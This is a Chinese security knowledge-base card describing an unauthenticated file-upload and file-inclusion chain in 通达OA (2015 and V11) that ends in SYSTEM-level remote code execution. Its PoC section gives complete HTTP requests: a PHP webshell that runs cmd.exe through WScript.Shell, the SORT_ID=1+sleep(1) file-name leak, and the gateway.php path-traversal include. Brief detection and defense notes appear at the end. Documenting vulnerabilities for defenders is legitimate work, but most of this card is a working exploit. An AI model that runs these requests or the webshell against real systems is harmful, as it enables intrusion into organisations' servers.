---
id: web-php-file-inclusion-tongda-oa-swfupload-aa-bb-txt-filename-gateway-include-getshell
title: 通达OA file_folder/swfupload.php 未授权上传：aa.txt/bb.txt（v11 为 SQL 报错回显）泄露随机文件名，gateway.php P 留空免会话包含 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: tongda-oa-swfupload-upload-filename-leak-gateway-include
tags:
- php
- oa
- tongda
- file-upload
- file-inclusion
- lfi
- auth-bypass
- filename-leak
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1203
  verified_at: '2026-12-14T01:37:17+08:00'
  notes: 已对照原文与全部20张图核对：swfupload.php 的 PHPSESSID session_id、each 变量覆盖、Filedata 上传与 is_uploadable、SORT_ID=0 写 aa.txt 否则 bb.txt、md5 响应；bb.txt 回读 ATTACHMENT_NAME；v11 SORT_ID=1+sleep(1) 触发 exequery 不安全的SQL语句回显文件名（图19）且文件已落盘；gateway.php P 留空免会话 json.url include 执行 whoami=nt authority\system（图20）；SORT_ID insert 注入 1919905652=root 与 form6.php 写29.txt 受 strip_tags 限制两条半链已按未成功处理。未执行 PoC。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-tongda-oa-swfupload-aa-bb-txt-filename-gateway-include-getshell/
draft: false
kb_aliases:
- 通达OA swfupload 未授权上传
- file_folder swfupload.php
- aa.txt bb.txt 泄露附件名
- 通达OA 2015 上传+包含
- gateway P 为空免登录包含
- 不安全的SQL语句 回显文件名
---

## 一句话结论

通达OA 的 `general/file_folder/swfupload.php` 未做登录校验：请求带 `PHPSESSID` 就直接 `session_id($_POST['PHPSESSID'])` 设会话，随后 `each($_GET)/each($_POST)` 变量覆盖，未认证即可把任意内容文件上传到 `attach/file_folder/<年月>/<随机数>.<原名>`；响应只回 md5、不含文件名，可从脚本写入 Web 可读的 `general/file_folder/aa.txt`（`SORT_ID=0`）或 `bb.txt`（否则）中的 INSERT 语句读出 `ATTACHMENT_NAME`，v11 删除该写文件逻辑后改用 `SORT_ID=1+sleep(1)` 触发 `exequery` 的「不安全的SQL语句」报错回显同样拿到文件名；最后向 `/ispirit/interface/gateway.php` 传 `json={"url":"../general/../attach/file_folder/<年月>/<文件名>"}`，`P` 留空即跳过会话校验，`include_once $url` 执行上传文件中的 PHP 代码（`COM('WScript.shell')`），获得 SYSTEM。

## 原理

- **未授权入口**：`swfupload.php` 开头 `include_once("inc/session.php")`；`if (!empty($_POST["PHPSESSID"]) && isset($_POST["PHPSESSID"])) { @session_id($_POST["PHPSESSID"]); }` 后直接 `session_start()`——会话 ID 由请求方指定，没有任何登录校验或 `auth` 引入。
- **变量覆盖**：`while (list($key,$value) = each($_GET)) { $$key = $value; }`，对 `$_POST` 同样处理（PHP 5 的 `each` 用法），请求参数全部变成同名变量。
- **上传与命名**：只检查 `$_FILES["Filedata"]` 存在、`is_uploaded_file`、`error==0`；`FILE_SORT==2` 时按 `$_SESSION["LOGIN_UID"]` 查个人容量（该拼接点被 `common.inc.php` 的 `CheckRequest` 拦截 `_SESSION` 等关键字，无法注入）。文件名只拦 `/`、`\` 并过 `is_uploadable` 后缀黑名单，`upload("Filedata","",false)` 落盘为 `<随机数>.<原文件名>`（如 `2015256231.b9c4573e…jpg`），目录为 `attach/file_folder/<年月>/`。
- **文件名泄露（老版本）**：上传后把 `insert into FILE_CONTENT(...)` 语句 `file_put_contents` 到当前目录 `./aa.txt`（`SORT_ID == "0"`）或 `./bb.txt`（`SORT_ID` 非 0），`general/file_folder/` 在 Web 根下可直接 GET，语句中的 `ATTACHMENT_ID`/`ATTACHMENT_NAME` 即上传文件信息；响应本身只是 `md5($_FILES["Filedata"]["tmp_name"] + rand())`，不是文件名。
- **文件名泄露（v11）**：v11 删除了写 aa/bb.txt 的代码；但插入 SQL 中 `$SORT_ID` 未参数化，`exequery` 执行前会做敏感函数检查，命中（如 `sleep`）就打印「不安全的SQL语句」+ 完整 SQL，`ATTACHMENT_NAME` 随之回显，用 `SORT_ID=1+sleep(1)` 即可在响应中拿到文件名。
- **免会话包含**：`ispirit/interface/gateway.php` 仅当 `$P != ""` 时校验正则并检查 `$_SESSION["LOGIN_USER_ID"]/["LOGIN_UID"]`，不满足回 `RELOGIN`；`$P` 留空直接进入 `$json` 分支：取 `url`、去掉开头 `/`，只要 `strpos($url,"general/") || strpos($url,"ispirit/") || strpos($url,"module/")` 成立就 `include_once $url`。用 `../general/../attach/file_folder/...` 既满足 `general/` 子串又穿越到附件目录。
- **为什么能执行**：PHP 包含时只解析文件里的 `<?php … ?>` 段，扩展名是 jpg/txt 不影响；上传内容为 `new COM("WScript.Shell")` 执行 `cmd.exe /c $_POST['cmd']` 并回显 `StdOut`，OA 进程权限高（案例 `whoami` 为 `nt authority\system`）。
- **未成功分支**：`general/workflow/document_list/input_form/form6.php` 把 `$MAINDOC_ID` 写 `29.txt`，但 `common.inc.php` 对参数做 `strip_tags`，无法写入 PHP 标签；`SORT_ID` 的 insert 注入虽能把 `unhex(conv(...))` 结果落进 `file_content.sort_id`（原文验证写入 `1919905652` 即 `root`），但列为 `int(11)`、无回显且被敏感函数检查限制，需二次注入点，原文未完成，均不作为手法。

## 触发条件

- 目标为通达OA 2015（aa/bb.txt 泄露文件名）或 V11（SQL 报错回显文件名）等仍保留该 `swfupload.php` 的版本，`/general/file_folder/swfupload.php` 与 `/ispirit/interface/gateway.php` 可访问且未修复。
- Web 为 Windows + PHP 且 `COM` 组件可用（命令执行载荷依赖 WScript.shell）。
- 附件目录与 `general/file_folder/` 可写可读，上传文件可被 include 读取。

## 利用步骤

1. 构造 multipart POST `/general/file_folder/swfupload.php`：`Filedata` 为内容为 PHP 代码的文件（扩展名 jpg/txt 均可）、`FILE_SORT=0`、`SORT_ID=1`（或 0）、`SMS_SELECT_REMIND=1` 等；响应为 32 位 md5，不含文件名。
2. 取随机文件名：
   - 2015 等老版本：GET `/general/file_folder/bb.txt`（`SORT_ID≠0`）或 `aa.txt`（`SORT_ID=0`），从 INSERT 语句的 `ATTACHMENT_NAME` 字段读出（形如 `<随机数>.<原名>`）；
   - V11：重传时令 `SORT_ID=1+sleep(1)`，响应「不安全的SQL语句」中同样含 `ATTACHMENT_NAME`。
3. POST `/ispirit/interface/gateway.php`，body 为 `json={"url":"../general/../attach/file_folder/<年月>/<文件名>"}&cmd=whoami`，`P` 不传或留空。
4. 响应回显命令结果（`nt authority\system`）即 RCE；把 `cmd` 换成任意命令或上传更完整的一句话。
5. 修复：更新通达OA 官方补丁；`swfupload.php` 加登录校验、附件目录禁止 include/解析。

## PoC

上传（原文抓包整理，2015 与 v11 均成功）：

```http
POST /general/file_folder/swfupload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="Filedata"; filename="1.txt"
Content-Type: text/plain

<?php
$phpwsh=new COM("Wscript.Shell") or die("Create Wscript.Shell Failed!");
$exec=$phpwsh->exec("cmd.exe /c ".$_POST['cmd']."");
$stdout=$exec->StdOut(); echo $stdout->ReadAll();
?>
------WebKitFormBoundary
Content-Disposition: form-data; name="FILE_SORT"

0
------WebKitFormBoundary
Content-Disposition: form-data; name="SORT_ID"

1
------WebKitFormBoundary--
```

文件名泄露（老版本）：`GET /general/file_folder/bb.txt`，内容形如
`insert into FILE_CONTENT(...) values (1,'b9c4573e…','','2020-03-22 11:30:20','2686@2003','b9c4573e…jpg','','','','')`。

文件名泄露（v11，SQL 报错回显）：`SORT_ID=1+sleep(1)` 时响应含
`不安全的SQL语句: sleep` + `…values (1+sleep(1),'…','','2020-03-22 16:25:17','296@2003','49565197…1.txt',…)`。

包含执行：

```http
POST /ispirit/interface/gateway.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

json={"url":"../general/../attach/file_folder/2003/49565197…1.txt"}&cmd=whoami
```

响应：`nt authority\system`。

## 变体与关联

- 同一 gateway 包含点 + 不同上传入口（`/ispirit/im/upload.php` 的 `$P` 认证绕过 + 文件名回显）：`web-php-file-inclusion-tongda-oa-113-uid-login-im-upload-gateway-lfi`；本卡的上传入口与文件名获取方式不同。
- 工具化组合利用（任意用户登录 + 登录后文件包含）：`web-php-file-inclusion-tongda-oa-any-user-login-lfi-getshell`。
- 变体：文件名也可从响应 md5 反推/目录爆破，但 aa/bb.txt 与 SQL 报错是原文验证的两条可靠途径；`gateway.php` 的 `P` 非空时必须有有效登录会话，留空则完全免认证。
- 关联（未成功，不单独成卡）：`swfupload.php` 的 `SORT_ID` insert 注入与 `form6.php` 写 `29.txt` 两条线，均受 `common.inc.php` 的 `strip_tags`/敏感函数检查限制。
- 边界：V11 已删除 aa/bb.txt 写入，但 SQL 报错泄露仍可用；若 `exequery` 报错被关闭或 `SORT_ID` 被过滤，需另找文件名回显；Linux 无 COM 时换通用 PHP 载荷。

## 检测与防御

- 防御：更新通达OA 补丁；`swfupload.php`、`gateway.php` 加登录校验；附件目录与 `general/file_folder/` 禁止 PHP 解析和直接包含；SQL 参数化并关闭错误回显。
- 检测：`/general/file_folder/swfupload.php` 收到未认证 multipart 上传且带 `PHPSESSID`/`FILE_SORT`/`SORT_ID` 参数；随后访问 `aa.txt`/`bb.txt`；`/ispirit/interface/gateway.php` 的 `json.url` 含 `../general/../attach/`、`ispirit/`、`module/` 等穿越特征；附件目录出现 `<随机数>.<原名>` 且内容含 `<?php` 的文件。
